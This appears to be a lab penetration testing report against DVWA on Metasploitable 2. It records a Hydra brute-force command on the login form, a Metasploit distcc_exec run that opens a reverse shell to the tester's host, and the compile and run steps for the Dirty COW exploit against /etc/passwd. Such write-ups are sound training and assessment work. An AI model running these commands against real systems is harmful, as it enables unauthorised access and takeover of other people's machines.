# DVWA Penetration Testing Report

## Executive Summary

This report documents the penetration testing conducted against the DVWA (Damn Vulnerable Web Application) hosted on Metasploitable 2. The objective was to identify and exploit vulnerabilities using both manual and automated methods. The test was conducted from a Kali Linux machine within a controlled lab environment.

## Methodology

- **Reconnaissance:** Identified the target IP (`192.168.0.105`) and ensured DVWA was running.
- **Brute Force Attack:** Performed HTTP POST brute-force attack using Hydra.
- **Remote Code Execution:** Used Metasploit to gain shell access via the `distcc_exec` exploit.
- **Privilege Escalation:** Conducted local exploit suggestion and attempted escalation via `setuid_nmap` and `dirtycow`.

## Detailed Findings

### Vulnerability 1: Weak Password - Brute Force via Hydra

- **Description:** The login page for DVWA is susceptible to brute force attacks.
- **Steps to Reproduce:**
  1. Run Hydra from Kali:
     ```
     hydra -l gordonb -P /usr/share/wordlists/rockyou.txt 192.168.0.105 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
     ```
  2. Found multiple valid passwords.
- **Impact:** Unauthorized access to DVWA as a guest user.
- **Risk Rating:** Medium
- **Tools Used:** Hydra

### Vulnerability 2: Remote Code Execution - `distcc_exec`

- **Description:** Remote code execution vulnerability in the distcc daemon.
- **Steps to Reproduce:**
  1. Launched Metasploit:
     ```
     use exploit/unix/misc/distcc_exec
     set RHOSTS 192.168.0.105
     set LHOST 192.168.0.104
     run
     ```
  2. Received reverse shell with user `daemon`.
- **Impact:** Remote command execution on the server.
- **Risk Rating:** High
- **Tools Used:** Metasploit

### Vulnerability 3: Local Privilege Escalation - `setuid_nmap`

- **Description:** A setuid bit on `nmap` allowed privilege escalation.
- **Steps to Reproduce:**
  1. Suggested by `local_exploit_suggester` in Metasploit.
  2. Exploit attempt failed due to inability to write the binary payload.
- **Impact:** Potential for root access.
- **Risk Rating:** High (if exploitable)
- **Tools Used:** Metasploit post module
- **Limitations:** Exploit failed to execute properly in the current session.

### Vulnerability 4: Dirty COW (CVE-2016-5195)

- **Description:** Race condition in the kernel's memory subsystem.
- **Steps to Reproduce:**
  1. Uploaded `dirty.c` exploit to `/tmp` on target.
  2. Compiled with:
     ```
     gcc -pthread dirty.c -o cowroot
     ```
  3. Executed with:
     ```
     ./cowroot /etc/passwd /tmp/newpasswd.txt
     ```
  4. No privilege escalation achieved due to mismatch of GLIBC version.
- **Impact:** Exploit did not work in this environment.
- **Risk Rating:** Medium
- **Tools Used:** Custom C exploit (`dirty.c`)
- **Limitations:** Kernel and library mismatch prevented success.

## Tools Used

- Kali Linux
- Hydra
- Metasploit Framework
- gcc (Kali)
- Custom exploits (dirty.c)

## Limitations

- Several exploits failed due to:
  - Read-only environment of live-boot Kali.
  - Dependency and GLIBC mismatches.
  - Non-permanent or unstable shell sessions.




